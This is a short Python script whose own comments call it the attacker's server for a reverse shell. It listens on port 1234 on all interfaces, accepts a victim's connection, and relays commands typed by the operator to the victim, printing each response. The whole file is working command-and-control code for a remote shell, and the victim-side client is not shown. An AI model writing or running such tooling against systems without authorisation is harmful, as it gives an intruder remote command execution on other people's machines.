import socket

# Server acts as the attacker
with socket.socket() as soc:
    # Listen on all network interfaces and wait for connection
    soc.bind(("0.0.0.0", 1234))
    soc.listen()
    print("Waiting for a connection...")
    client, address = soc.accept()
    print(f"Connection established with {address}")

    command = ""
    # Attacker enters command, send to victim and wait for response
    while command.lower() != "q":
        command = input("Enter Command>>> ")  
        if not command.strip():
            continue 
        client.send(command.encode())  
        
        output = client.recv(4096).decode() 
        print(output)
